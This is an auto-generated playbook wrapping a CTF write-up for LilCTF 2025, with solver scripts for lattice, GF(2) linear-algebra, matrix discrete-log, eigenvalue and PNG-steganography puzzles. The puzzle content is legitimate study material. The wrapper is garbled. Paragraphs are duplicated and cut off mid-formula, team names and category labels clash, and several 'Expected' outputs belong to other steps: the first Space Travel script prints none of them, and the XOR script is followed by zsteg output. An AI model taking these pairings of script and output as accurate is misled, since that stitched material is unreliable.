# LilCTF2025 - X1cT34m

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25D7852ED59AA233`
> Repository: Lil-House/LilCTF-2025
> Original path: players-writeup/X2cT34m/writeup.md
> Source: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/X2cT34m/writeup.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** LilCTF 2025
**Difficulty:** 

## Description

一开始无脑写格发现 800\*600 的复杂度太大，后面开始考虑从仿射子空间思考，发现 vecs 是个 13 维的向量空间，但是 vecs 长度为 4096 应该对应的是个 12 维的空间，这样才能正好把 800 位的 key 映射为 600 位，然后就能利用已知的 600 组关系得出唯一解。 所以开始考虑把 13 维变换到 12 维上去，然后测试发现，该 13 维空间是在 12 维空间上加了一个偏移向量产生的，也就是原 12 维空间第一个向量就是原点。也就有这样一个从 16 维到 12 维的映射 $$ v_{12}\cdot G + v_{0} = v_{16} $$ 于是可以将 $$ <REDACTED_FLAG>\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ 转化为如下式子 $$ (K'_{1\times 600}\cdot diag(\underbrace{G,G,\cdots ,G} _{50})+v_0)\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ $$ \Rightarrow K'_{1\times 600}\cdot (diag(\underbrace{G,G,\cdots ,G} _{50})\cdot <REDACTED_FLAG>) = <REDACTED_FLAG>-v_0\cdot <REDACTED_FLAG> $$ 解形如 $$ xA=B $$ 的矩阵即可得到映射后的 K，按映射方式转换回去即可得到 key 下面放上 AI 和我手搓的两个 exp，处理思路有一点点

## Concept

一开始无脑写格发现 800\*600 的复杂度太大，后面开始考虑从仿射子空间思考，发现 vecs 是个 13 维的向量空间，但是 vecs 长度为 4096 应该对应的是个 12 维的空间，这样才能正好把 800 位的 key 映射为 600 位，然后就能利用已知的 600 组关系得出唯一解。 所以开始考虑把 13 维变换到 12 维上去，然后测试发现，该 13 维空间是在 12 维空间上加了一个偏移向量产生的，也就是原 12 维空间第一个向量就是原点。也就有这样一个从 16 维到 12 维的映射 $$ v_{12}\cdot G + v_{0} = v_{16} $$ 于是可以将 $$ <REDACTED_FLAG>\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ 转化为如下式子 $$ (K'_{1\times 600}\cdot diag(\underbrace{G,G,\cdots ,G} _{50})+v_0)\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ $$ \Rightarrow K'_{1\times 600}\cdot (diag(\underbrace{G,G,\cdots ,G} _{50})\cdot <REDACTED_FLAG>) = <REDACTED_FLAG>-v_0\cdot <REDACTED_FLAG> $$ 解形如 $$ xA=B $$ 的矩阵即可得到映射后的 K，按映射方式转换回去即可得到 key 下面放上 AI 和我手搓的两个 exp，处理思路有一点点

## Objective

Reproduce the documented solution for LilCTF2025 - X1cT34m and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- baaaaaag
- Space Travel
- Space Travel (command 2)
- Linear

## Tools

python, pwntools, gdb, strings, file, zsteg, radare2, jadx, pycryptodome, sage, fpylll

## Phases

### analysis: baaaaaag

背包密码，通解板子，调一下 BKZ 的 block 大小就能出了

```text
from Crypto.Cipher import AES
from Crypto.Util.number import *
import hashlib

a = [965032030645819473226880279, 699680391768891665598556373, 1022177754214744901247677527, 680767714574395595448529297, 1051144590442830830160656147, 1168660688736302219798380151, 796387349856554292443995049, 740579849809188939723024937, 940772121362440582976978071, 787438752754751885229607747, 1057710371763143522769262019, 792170184324681833710987771, 912844392679297386754386581, 906787506373115208506221831, 1073356067972226734803331711, 1230248891920689478236428803, 713426848479513005774497331, 979527247256538239116435051, 979496765566798546828265437, 836939515442243300252499479, 1185281999050646451167583269, 673490198827213717568519179, 776378201435505605316348517, 809920773352200236442451667, 1032450692535471534282750757, 1116346000400545215913754039, 1147788846283552769049123803, 994439464049503065517009393, 825645323767262265006257537, 1076742721724413264636318241, 731782018659142904179016783, 656162889354758353371699131, 1045520414263498704019552571, 1213714972395170583781976983, 949950729999198576080781001, 1150032993579134750099465519, 975992662970919388672800773, 1129148699796142943831843099, 898871798141537568624106939, 997718314505250470787513281, 631543452089232890507925619, 831335899173370929279633943, 1186748765521175593031174791, 884252194903912680865071301, 1016020417916761281986717467, 896205582917201847609656147, 959440423632738884107086307, 993368100536690520995612807, 702602277993849887546504851, 1102807438605649402749034481, 629539427333081638691538089, 887663258680338594196147387, 1001965883259152684661493409, 1043811683483962480162133633, 938713759383186904819771339, 1023699641268310599371568653, 784025822858960757703945309, 986182634512707587971047731, 1064739425741411525721437119, 1209428051066908071290286953, 667510673843333963641751177, 642828919542760339851273551, 1086628537309368288204342599, 1084848944960506663668298859, 667827295200373631038775959, 752634137348312783761723507, 707994297795744761368888949, 747998982630688589828284363, 710184791175333909291593189, 651183930154725716807946709, 724836607223400074343868079, 1118993538091590299721647899]
b = 34962396275078207988771864327

ciphertext = b'Lo~G\xf46>\xd609\x8e\x8e\xf5\xf83\xb5\xf0\x8f\x9f6&\xea\x02\xfa\xb1_L\x85\x93\x93\xf7,`|\xc6\xbe\x05&\x85\x8bC\xcd\xe6?TV4q'

S = b
M = a

ge = Matrix(ZZ,len(M)+1)
for i in range(len(M)):
    ge[i,i] = 2
    ge[i,-1] = M[i]
    ge[-1,i] = 1
ge[-1,-1] = S
Ge = ge.BKZ(block_size = 30)
# print(Ge)for row in Ge:
    m1, m2 = "", ""
    if row[-1] != 0 or set(row[:-1]) != {-1, 1}:
        continue
    print(row)
    for i in row[:-1]:
        m1 += str((i + 1) // 2)
        m2 += str((i + 1) // 2 ^^ 1)
    p1 = int(m1[::-1],2)
    print(p1)
    p2 = int(m2[::-1],2)
    print(p2)

    key = hashlib.sha256(str(p1).encode()).digest()
    cipher = AES.new(key, AES.MODE_ECB)
    flag = cipher.decrypt(ciphertext)
    print(flag)

    key = hashlib.sha256(str(p2).encode()).digest()
    cipher = AES.new(key, AES.MODE_ECB)
    flag = cipher.decrypt(ciphertext)
    print(flag)

# <REDACTED_FLAG>
```

### analysis: Space Travel

一开始无脑写格发现 800\*600 的复杂度太大，后面开始考虑从仿射子空间思考，发现 vecs 是个 13 维的向量空间，但是 vecs 长度为 4096 应该对应的是个 12 维的空间，这样才能正好把 800 位的 key 映射为 600 位，然后就能利用已知的 600 组关系得出唯一解。 所以开始考虑把 13 维变换到 12 维上去，然后测试发现，该 13 维空间是在 12 维空间上加了一个偏移向量产生的，也就是原 12 维空间第一个向量就是原点。也就有这样一个从 16 维到 12 维的映射 $$ v_{12}\cdot G + v_{0} = v_{16} $$ 于是可以将 $$ <REDACTED_FLAG>\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ 转化为如下式子 $$ (K'_{1\times 600}\cdot diag(\underbrace{G,G,\cdots ,G} _{50})+v_0)\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ $$ \Rightarrow K'_{1\tim

```text
from Crypto.Cipher import AES
from hashlib import md5

gift = ...
enc = ...
vecs = ...

F = GF(2)

V16 = VectorSpace(F, 16)
V600 = VectorSpace(F, 600)
V800 = VectorSpace(F, 800)

vecs_vec = [V16(list(map(int, b))) for b in vecs]
v0 = vecs_vec[0]
vecs_vec = [v-v0 for v in vecs_vec]

V = span(vecs_vec)
assert V.dimension() == 12

G = Matrix(F, V.basis())    # 12 x 16 matrix

G50 = block_diagonal_matrix([G]*50) # 600 x 800 matrix
v50 = V800([*v0]*50) # 800-dimensional vector

N = Matrix(F, 800, 600)
for i in range(600):
    N.set_column(i, list(map(int, bin(gift[i][0])[2:].zfill(800))))

H = V600([i[1] for i in gift])

A = G50*N
B = H - v50 * N

K = A.solve_left(B)
K = K * G50 + v50
key = int("".join(map(str, K)), 2)
key_md5 = md5(str(key).encode()).digest()
print(f"Key: {key_md5.hex()}")

print(AES.new(key=md5(str(key).encode()).digest(), nonce=b"Tiffany", mode=AES.MODE_CTR).decrypt(enc))

# Key: 6acd53e24eb5b025973a59b501589c4d
# Flag: <REDACTED_FLAG>
```

**Expected:** [*] Step 1: Characterizing the affine subspace...
    - Chose translation vector v0: (0, 1, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1, 0, 0, 0)
    - Successfully found a basis of 12 vectors for the linear subspace W.

[*] Step 2: Building the 600x600 linear system...
    - System Ax=b constructed successfully.

[*] Step 3: Solving the system and reconstructing the key...
    - System solved. Found the 600 coefficients.
    - Successfully reconstructed the 800-bit key.

[*] Step 4: Decrypting the flag...
    - AES Key (hex): 6acd53e24eb5b025973a59b501589c4d

========================================
b'<REDACTED_FLAG>'
========================================

### analysis: Space Travel (command 2)

一开始无脑写格发现 800\*600 的复杂度太大，后面开始考虑从仿射子空间思考，发现 vecs 是个 13 维的向量空间，但是 vecs 长度为 4096 应该对应的是个 12 维的空间，这样才能正好把 800 位的 key 映射为 600 位，然后就能利用已知的 600 组关系得出唯一解。 所以开始考虑把 13 维变换到 12 维上去，然后测试发现，该 13 维空间是在 12 维空间上加了一个偏移向量产生的，也就是原 12 维空间第一个向量就是原点。也就有这样一个从 16 维到 12 维的映射 $$ v_{12}\cdot G + v_{0} = v_{16} $$ 于是可以将 $$ <REDACTED_FLAG>\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ 转化为如下式子 $$ (K'_{1\times 600}\cdot diag(\underbrace{G,G,\cdots ,G} _{50})+v_0)\cdot <REDACTED_FLAG>=<REDACTED_FLAG> $$ $$ \Rightarrow K'_{1\tim

```text
from Crypto.Cipher import AES
from hashlib import md5

gift = ...
enc = ...
vecs = ...

print("[*] Step 1: Characterizing the affine subspace...")

# 定义二元有限域 GF(2)
F = GF(2)

# 定义16维向量空间，用于处理 vecs 中的向量
V16 = VectorSpace(F, 16)

# 将 vecs 中的十六进制字符串转换为 GF(2) 上的向量
vecs_vec = [V16(list(map(int, b))) for b in vecs]

# 选择 v0 作为偏移向量
v0 = vecs_vec[0]
print(f"    - Chose translation vector v0: {v0}")

# 计算线性子空间 W 的生成元
W_gens = [v - v0 for v in vecs_vec]

# 创建线性子空间 W 并计算其基
W = V16.subspace(W_gens)
W_basis = W.basis()

# 检查维度是否为12
if len(W_basis) != 12:
    print(f"[!] Warning: Dimension of the linear subspace is {len(W_basis)}, expected 12.")
else:
    print(f"    - Successfully found a basis of 12 vectors for the linear subspace W.")

# --- 第 2 步: 构建 600x600 的线性方程组 ---

print("\n[*] Step 2: Building the 600x600 linear system...")

# 定义800维向量空间，用于处理完整的密钥和nonce
V800 = VectorSpace(F, 800)

# 计算 800 位的基准密钥 K_base (v0 || v0 || ... || v0)
K_base_list = []
for _ in range(50):
    K_base_list.extend(v0)
K_base = V800(K_base_list)

# 构建 600 个 800 维的扩展基向量 B_{j,i}
# B_vectors[k] 对应未知数 c_{j,i}，其中 k = j*12 + i
B_vectors = []
for j in range(50):       # 对应 50 个块
    for i in range(12):   # 对应 12 个基向量
        temp_vec = V800.zero_vector()
        # 将第 i 个基向量 b_i 放置在第 j 个块的位置
        for bit_idx in range(16):
            temp_vec[j*16 + bit_idx] = W_basis[i][bit_idx]
        B_vectors.append(temp_vec)

# 初始化系数矩阵 M 和常数向量 y
M = matrix(F, 600, 600)
y = vector(F, 600)

# 填充矩阵 M 和向量 y
for k in range(600):
    nonce_int, parity = gift[k]
    # 将 nonce 整数转换为 800 位向量
    # Sage 的 integer_to_vector 默认是 little-endian，但对于点积不影响
    n_vec = V800([int(bit) for bit in bin(nonce_int)[2:].zfill(800)])

    # 计算方程右边的常数项: parity + (n · K_base)
    y[k] = parity + n_vec.dot_product(K_base)

    # 计算方程左边的系数 (矩阵 M 的一行)
    for l in range(600):
        M[k, l] = n_vec.dot_product(B_vectors[l])

print("    - System Ax=b constructed successfully.")

# --- 第 3 步: 求解方程并恢复密钥 ---

print("\n[*] Step 3: Solving the system and reconstructing the key...")

try:
    # 求解 c_{j,i} 系数
    coeffs = M.solve_right(y)
    print("    - System solved. Found the 600 coefficients.")
except ValueError:
    print("[!] Error: The matrix is singular. Cannot find a unique solution.")
    exit()

# 使用系数恢复50个16位密钥块
key_blocks = []
for j in range(50):
    current_block = v0
    for i in range(12):
        # c_{j,i} * b_i
        coeff_idx = j * 12 + i
        term = coeffs[coeff_idx] * W_basis[i]
        current_block += term
    key_blocks.append(current_block)

# 拼接所有块得到完整的800位密钥向量
key_vec_list = []
for block in key_blocks:
    key_vec_list.extend(block)
key_vec = V800(key_vec_list)

# 将密钥向量转换为大整数
key_int_str = "".join(map(str, key_vec))
key_int = int(key_int_str, 2)

print(f"    - Successfully reconstructed the 800-bit key.")
# print(f"    - Key (int): {key_int}")

# --- 第 4 步: 解密 Flag ---

print("\n[*] Step 4: Decrypting the flag...")

# 计算AES密钥
aes_key = md5(str(key_int).encode()).digest()
print(f"    - AES Key (hex): {aes_key.hex()}")

# 使用 AES-CTR 进行解密
cipher = AES.new(key=aes_key, mode=AES.MODE_CTR, nonce=b"Tiffany")
flag = cipher.decrypt(enc)

print("\n" + "="*40)
print(flag)
print("="*40)
```

**Expected:** [*] Step 1: Characterizing the affine subspace...
    - Chose translation vector v0: (0, 1, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1, 0, 0, 0)
    - Successfully found a basis of 12 vectors for the linear subspace W.

[*] Step 2: Building the 600x600 linear system...
    - System Ax=b constructed successfully.

[*] Step 3: Solving the system and reconstructing the key...
    - System solved. Found the 600 coefficients.
    - Successfully reconstructed the 800-bit key.

[*] Step 4: Decrypting the flag...
    - AES Key (hex): 6acd53e24eb5b025973a59b501589c4d

========================================
b'<REDACTED_FLAG>'
========================================

### analysis: Linear

和背包密码类似，直接构造格，为了保证目标向量最后为 0，需要整体乘以 K，最后一项为 0 时，得到的 x 一定是一组有效解。 $$ \left( x_1, x_2, \ldots, x_n, 1 \right) \<REDACTED_FLAG> 1 & 0 & \cdots & 0 & K a_1 \\ 0 & 1 & \cdots & 0 & K a_2 \\ \vdots & \vdots & \ddots & \vdots & \vdots \\ 0 & 0 & \cdots & 1 & K a_n \\ 0 & 0 & \cdots & 0 & -K b \<REDACTED_FLAG> = \left( x_1, x_2, \ldots, x_n, 0 \right) $$ 由于限时 10 秒，只能用脚本提交，这里用在 linux 下用 fpylll 库代替 sage 的 LLL。

```text
from fpylll import IntegerMatrix, LLL, FPLLL
from Crypto.Util.number import *
import random
from pwn import *
import ast

# import re

def process_matrices(matrix1, matrix2):
    nrows = 16
    ncols = 32

    # A = [[random.randint(1, 1919810) for _ in range(ncols)] for _ in range(nrows)]
    # x = [random.randint(1, 114514) for _ in range(ncols)]
    # b = [sum(A[i][j] * x[j] for j in range(ncols)) for i in range(nrows)]
    A = matrix1
    b = matrix2
    K = 1000000

    # print(f"A = {A}")
    # print(f"b = {b}")
    # print(f"x = {x}")
    dim = nrows + ncols

    M = IntegerMatrix(dim, dim)

    for i in range(ncols):
        M[i, i] = 1
        for j in range(nrows):
            M[i, ncols + j] = A[j][i] * K

    for j in range(nrows):
        M[ncols, ncols + j] = -b[j] * K

    L = LLL.reduction(M)

    for line in M:
        line = list(line)
        if all(x == 0 for x in line[ncols:]) and all(x != 0 for x in line[:ncols]):
            # print(f"x = {line[:ncols]}")
            return line[:ncols]

def parse_matrix(matrix_str):
    """将字符串形式的矩阵解析为二维列表"""
    # 去除空行并分割每行
    lines = [line.strip() for line in matrix_str.strip().split("\n") if line.strip()]
    # 分割每行元素并转换为整数
    return [list(map(int, line.split())) for line in lines]

def format_matrix(matrix):
    """将二维列表格式化为字符串形式的矩阵"""
    return "\n".join([" ".join(map(str, row)) for row in matrix]) + "\n"

def main():
    # 配置连接信息
    host = "challenge.xinshi.fun"  # 替换为目标主机地址
    port = 42749  # 替换为目标端口

    # 建立连接
    try:
        io = remote(host, port)
        print(f"成功连接到 {host}:{port}")
    except Exception as e:
        print(f"连接失败: {e}")
        return

    try:
        # io.interactive()
        # 接收第一个矩阵
        print("接收第一个矩阵...")
        matrix1_str = io.recvline().decode().strip()
        matrix1 = ast.literal_eval(matrix1_str)

        # 接收第二个矩阵
        print("接收第二个矩阵...")
        matrix2_str = io.recvline().decode().strip()
        matrix2 = ast.literal_eval(matrix2_str)

        # 等待服务器提示
        print(io.recvuntil(":").decode().strip())

        # 处理矩阵
        print("处理矩阵中...")
        result_matrix = process_matrices(matrix1, matrix2)
        print(result_matrix)

        # 发送结果矩阵
        print("发送结果矩阵...")
        result_str = " ".join(map(str, result_matrix))
        io.sendline(result_str.encode())

        # 等待服务器提示
        print(io.recvline())
        io.interactive()

        # 可以根据需要接收服务器的响应
        # response = p.recvall().decode()
        # print(f"服务器响应: {response}")

    except Exception as e:
        print(f"处理过程中出错: {e}")
    finally:
        # 关闭连接
        io.close()
        print("\n连接已关闭")

if __name__ == "__main__":
    main()
```

**Expected:** ┌──(my-venv)(root㉿Spreng)-[/home/spreng/work]
└─# python l.py
[+] Opening connection to challenge.xinshi.fun on port 42749: Done
成功连接到 challenge.xinshi.fun:42749
接收第一个矩阵...
接收第二个矩阵...
/home/spreng/work/l.py:84: BytesWarning: Text is not bytes; assuming ASCII, no guarantees. See https://docs.pwntools.com/#bytes
  print(io.recvuntil(":").decode().strip())
Enter your solution:
处理矩阵中...
[25959, 83641, 102653, 27149, 93181, 56, 57217, 110724, 10708, 102370, 21136, 17936, 93512, 99679, 77682, 57788, 29224, 86747, 19551, 30349, 11090, 65057, 109302, 89730, 5474, 37177, 84033, 69633, 19653, 47319, 32133, 62434]
发送结果矩阵...
b' Bravo! Here is your flag:\n'
[*] Switching to interactive mode
<REDACTED_FLAG>

### analysis: **ez_math**

C 和 diag(lambda1, lambda2)是相似矩阵，计算特征值即可。

Documented artifact:
v1 = [getPrime(128), getPrime(128)]
v2 = [getPrime(128), getPrime(128)]

A = matrix(GF(p), [v1, v2])
B = matrix(GF(p), [mul(v1, lambda1), mul(v2, lambda2)])
C = A.inverse() * B

### analysis: **ez_math** (command 2)

C 和 diag(lambda1, lambda2)是相似矩阵，计算特征值即可。

```text
from Crypto.Util.number import *

p = 9620154777088870694266521670168986508003314866222315790126552504304846236696183733266828489404860276326158191906907396234236947215466295418632056113826161
C = [
    [
        7062910478232783138765983170626687981202937184255408287607971780139482616525215270216675887321965798418829038273232695370210503086491228434856538620699645,
        7096268905956462643320137667780334763649635657732499491108171622164208662688609295607684620630301031789132814209784948222802930089030287484015336757787801,
    ],

[
    7341430053606172329602911405905754386729224669425325419124733847060694853483825396200841609125574923525535532184467150746385826443392039086079562905059808,
    2557244298856087555500538499542298526800377681966907502518580724165363620170968463050152602083665991230143669519866828587671059318627542153367879596260872,
]]

C = matrix(GF(p), C)  # 示例矩阵C

# 求C的特征值（即λ1和λ2）
eigenvalues = C.eigenvalues()
lambda1, lambda2 = eigenvalues

m1, m2 = long_to_bytes(int(lambda1)), long_to_bytes(int(lambda2))

flag = b"<REDACTED_FLAG>"
print(flag)
```

### analysis: **mid_math**

矩阵 DLP

```text
from Crypto.Util.number import *
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

p = 14668080038311483271
C = [[11315841881544731102, 2283439871732792326, 6800685968958241983, 6426158106328779372, 9681186993951502212], [4729583429936371197, 9934441408437898498, 12454838789798706101, 1137624354220162514, 8961427323294527914], [12212265161975165517, 8264257544674837561, 10531819068765930248, 4088354401871232602, 14653951889442072670], [6045978019175462652, 11202714988272207073, 13562937263226951112, 6648446245634067896, 13902820281072641413], [1046075193917103481, 3617988773170202613, 3590111338369894405, 2646640112163975771, 5966864698750134707]]
D = [[1785348659555163021, 3612773974290420260, 8587341808081935796, 4393730037042586815, 10490463205723658044], [10457678631610076741, 1645527195687648140, 13013316081830726847, 12925223531522879912, 5478687620744215372], [9878636900393157276, 13274969755872629366, 3231582918568068174, 7045188483430589163, 5126509884591016427], [4914941908205759200, 7480989013464904670, 5860406622199128154, 8016615177615097542, 13266674393818320551], [3005316032591310201, 6624508725257625760, 7972954954270186094, 5331046349070112118, 6127026494304272395]]
msg = b"\xcc]B:\xe8\xbc\x91\xe2\x93\xaa\x88\x17\xc4\xe5\x97\x87@\x0fd\xb5p\x81\x1e\x98,Z\xe1n`\xaf\xe0%:\xb7\x8aD\x03\xd2Wu5\xcd\xc4#m'\xa7\xa4\x80\x0b\xf7\xda8\x1b\x82k#\xc1gP\xbd/\xb5j"
n = 5

G = matrix(GF(p), n, n, C)
H = matrix(GF(p), n, n, D)

G_Jor, P = G.jordan_form(transformation=True)
H_Jor = ~P * H * P

print(G_Jor, H_Jor)
key = discrete_log(H_Jor[1][1], G_Jor[1][1], p-1)
key = pad(long_to_bytes(key), 16)
aes = AES.new(key,AES.MODE_ECB)
flag = aes.decrypt(pad(msg, 64))
print(flag)
# b'<REDACTED_FLAG>\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\x15\xd5\x98\x0f\xd7\xa1\x05\xe8%b:\xb7\x96\xc6\xaf\x05\x1b\xd5\x98\x0f\xd7\xa1\x05\xe8%b:\xb7\x96\xc6\xaf\x05\x1b\xd5\x98\x0f\xd7\xa1\x05\xe8%b:\xb7\x96\xc6\xaf\x05\x1b\xd5\x98\x0f\xd7\xa1\x05\xe8%b:\xb7\x96\xc6\xaf\x05\x1b'
```

### analysis: PNG Master

直接 zsteg 把 flag1，2 给提取出来 上面的我 base64 解码的内容再 form hex 可以拿到部分 flag 的 然后这里夹杂的其余部分，我用 zilb 解压，发现那个 extracted 块可以拿到个压缩包 这里的 hint 文本是零宽字符隐写，解密内容是与文件名 xor xor 后，拿到了这个 flag3:k6=/%&&"14~p,2&r3#!yu8-7d 这里有个小坑，就是异或密钥不能有扩展名，就是说密钥需要换成 secret

Documented artifact:
<REDACTED_FLAG>

**Expected:** yolo@Yolo:~/Desktop/timu$ zsteg 155008_misc-PNG_M@st3r.png
[?] 112 bytes of extra data after image end (IEND), offset = 0x6f8dd
[?] 270 bytes of extra data after zlib stream
extradata:0         .. text: "6K6p5L2g6Zq+6L+H55qE5LqL5oOF77yM5pyJ5LiA5aSp77yM5L2g5LiA5a6a5Lya56yR552A6K+05Ye65p2lZmxhZzE6NGM0OTRjNDM1NDQ2N2I="
extradata:1         .. file: zlib compressed data
    00000000: 78 9c 0b f0 66 66 e1 62  00 81 83 35 bc d1 41 06  |x...ff.b...5..A.|
    00000010: ee ef 14 80 6c 10 06 89  16 a7 26 17 a5 96 e8 25  |....l.....&....%|
    00000020: 65 e6 89 72 32 89 86 f9  b9 86 84 38 86 39 bb 06  |e..r2......8.9..|
    00000030: 84 38 04 08 b9 c6 84 8a  07 08 b9 85 86 8b 07 3a  |.8.............:|
    00000040: bb 30 06 00 cd 11 01 ea  e0 60 90 ae e5 8d fe 91  |.0.......`......|
    00000050: ce b0 35 1e c8 3b 0c 16  61 60 c8 c8 cc 2b d1 2b  |..5..;..a`...+.+|
    00000060: a9 28 89 f5 35 e4 6a 30  e0 f9 53 25 3b 67 4d 53  |.(..5.j0..S%;gMS|
    00000070: c7 6c fe 82 8e 05 cd 8b  34 7e 4c bf

### analysis: PNG Master (command 2)

直接 zsteg 把 flag1，2 给提取出来 上面的我 base64 解码的内容再 form hex 可以拿到部分 flag 的 然后这里夹杂的其余部分，我用 zilb 解压，发现那个 extracted 块可以拿到个压缩包 这里的 hint 文本是零宽字符隐写，解密内容是与文件名 xor xor 后，拿到了这个 flag3:k6=/%&&"14~p,2&r3#!yu8-7d 这里有个小坑，就是异或密钥不能有扩展名，就是说密钥需要换成 secret

```text
import zlib

with open('extracted_data1.zlib', 'rb') as f:
    data1 = f.read()

try:
    decompressed_data1 = zlib.decompress(data1)
    print("--- Data from extracted_data1.zlib ---")
    print(decompressed_data1)
    with open('unpacked1.dat', 'wb') as f_out:
        f_out.write(decompressed_data1)
except Exception as e:
    print(f"Failed to decompress data1: {e}")

print("\n" + "="*50 + "\n")

with open('extracted_data2.zlib', 'rb') as f:
    data2 = f.read()

try:
    decompressed_data2 = zlib.decompress(data2)
    print("--- Data from extracted_data2.zlib ---")
    print(decompressed_data2)

    with open('unpacked2.dat', 'wb') as f_out:
        f_out.write(decompressed_data2)
except Exception as e:
    print(f"Failed to decompress data2: {e}")

---
yolo@Yolo:~/Desktop/timu$ python tiqu.py
--- Data from extracted_data1.zlib ---
b'PK\x03\x04\n\x00\x00\x00\x00\x00\xc1|\r[R0G\xee \x00\x00\x00 \x00\x00\x00\n\x00\x00\x00secret.bin\x15\t\x02\x15VNETTAVCEPT@P\x12E\\U\x17P\x12FUW\x17QCD\x01PK\x03\x04\x14\x00\x00\x00\x08\x00\x1b}\r[\xf8g\x00\xb5_\x00\x00\x00\xc3\x00\x00\x00\x08\x00\x00\x00hint.txt]M1\n\x800\x0c\xfcz\x1d\x9c\xac\x82\x88\x9b\x0fp\x88\xa0\x83\xa2(\xf8\x97\xd0\x88N\xfd\x82\xb1\xa5\xb1\x14\xc2q\xb9\xdc]\xae\xb6\xbe\xe7\xcal\xc5\x935\xf6\xd0\xa8JT\xda\xee\'*`"\x9c\xc6\x89\xba\x9e\xf2\xc5\xac\x83\xf3\x00c _\xca\xd9\xfe,#O\xec\xf4W\xe9\x8cW\xdf O\x13]\xda\x12=(\xf0\x02PK\x01\x02?\x00\n\x00\x00\x00\x00\x00\xc1|\r[R0G\xee \x00\x00\x00 \x00\x00\x00\n\x00$\x00\x00\x00\x00\x00\x00\x00 \x00\x00\x00\x00\x00\x00\x00secret.bin\n\x00 \x00\x00\x00\x00\x00\x01\x00\x18\x00]\xd3=2%\x0c\xdc\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00PK\x01\x02?\x00\x14\x00\x00\x00\x08\x00\x1b}\r[\xf8g\x00\xb5_\x00\x00\x00\xc3\x00\x00\x00\x08\x00$\x00\x00\x00\x00\x00\x00\x00 \x00\x00\x00H\x00\x00\x00hint.txt\n\x00 \x00\x00\x00\x00\x00\x01\x00\x18\x00\xc1\xebz\x98%\x0c\xdc\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00PK\x05\x06\x00\x00\x00\x00\x02\x00\x02\x00\xb6\x00\x00\x00\xcd\x00\x00\x00\x00\x00'

==================================================

Failed to decompress data2: Error -3 while decompressing data: invalid stored block lengths
yolo@Yolo:~/Desktop/timu$ mv unpacked1.dat flag.zip
yolo@Yolo:~/Desktop/timu$ unzip flag.zip
Archive:  flag.zip
 extracting: secret.bin
  inflating: hint.txt
---
```

**Expected:** yolo@Yolo:~/Desktop/timu$ zsteg 155008_misc-PNG_M@st3r.png
[?] 112 bytes of extra data after image end (IEND), offset = 0x6f8dd
[?] 270 bytes of extra data after zlib stream
extradata:0         .. text: "6K6p5L2g6Zq+6L+H55qE5LqL5oOF77yM5pyJ5LiA5aSp77yM5L2g5LiA5a6a5Lya56yR552A6K+05Ye65p2lZmxhZzE6NGM0OTRjNDM1NDQ2N2I="
extradata:1         .. file: zlib compressed data
    00000000: 78 9c 0b f0 66 66 e1 62  00 81 83 35 bc d1 41 06  |x...ff.b...5..A.|
    00000010: ee ef 14 80 6c 10 06 89  16 a7 26 17 a5 96 e8 25  |....l.....&....%|
    00000020: 65 e6 89 72 32 89 86 f9  b9 86 84 38 86 39 bb 06  |e..r2......8.9..|
    00000030: 84 38 04 08 b9 c6 84 8a  07 08 b9 85 86 8b 07 3a  |.8.............:|
    00000040: bb 30 06 00 cd 11 01 ea  e0 60 90 ae e5 8d fe 91  |.0.......`......|
    00000050: ce b0 35 1e c8 3b 0c 16  61 60 c8 c8 cc 2b d1 2b  |..5..;..a`...+.+|
    00000060: a9 28 89 f5 35 e4 6a 30  e0 f9 53 25 3b 67 4d 53  |.(..5.j0..S%;gMS|
    00000070: c7 6c fe 82 8e 05 cd 8b  34 7e 4c bf

### analysis: PNG Master (command 3)

直接 zsteg 把 flag1，2 给提取出来 上面的我 base64 解码的内容再 form hex 可以拿到部分 flag 的 然后这里夹杂的其余部分，我用 zilb 解压，发现那个 extracted 块可以拿到个压缩包 这里的 hint 文本是零宽字符隐写，解密内容是与文件名 xor xor 后，拿到了这个 flag3:k6=/%&&"14~p,2&r3#!yu8-7d 这里有个小坑，就是异或密钥不能有扩展名，就是说密钥需要换成 secret

Documented artifact:
file_to_decrypt = 'secret.bin'
key_string = 'secret'
output_file = 'final_flag_part.txt'
try:
    with open(file_to_decrypt, 'rb') as f:
        file_content = f.read()

    key_bytes = key_string.encode('utf-8')
    key_len = len(key_bytes)

    decrypted_data = bytearray()

    for i in range(len(file_content)):
        decrypted_byte = file_content[i] ^ key_bytes[i % key_len]
        decrypted_data.append(decrypted_byte)

    final_text = decrypted_data.decode('utf-8', errors='ignore')
    print(">>> 解密成功！最终的flag片段是：")
    print(final_text)

    with open(output_file, 'w') as f:
        f.write(final_text)
    print(f"\n结果也已保存到文件: {output_file}")

except FileNotFoundError:
    print(f"错误: 没有找到文件 '{file_to_decrypt}'")
except Exception as e:
    print(f"发生错误: {e}")

'''
>>> 解密成功！最终的flag片段是：
flag3:61733765725f696e5f504e477d
'''

**Expected:** yolo@Yolo:~/Desktop/timu$ zsteg 155008_misc-PNG_M@st3r.png
[?] 112 bytes of extra data after image end (IEND), offset = 0x6f8dd
[?] 270 bytes of extra data after zlib stream
extradata:0         .. text: "6K6p5L2g6Zq+6L+H55qE5LqL5oOF77yM5pyJ5LiA5aSp77yM5L2g5LiA5a6a5Lya56yR552A6K+05Ye65p2lZmxhZzE6NGM0OTRjNDM1NDQ2N2I="
extradata:1         .. file: zlib compressed data
    00000000: 78 9c 0b f0 66 66 e1 62  00 81 83 35 bc d1 41 06  |x...ff.b...5..A.|
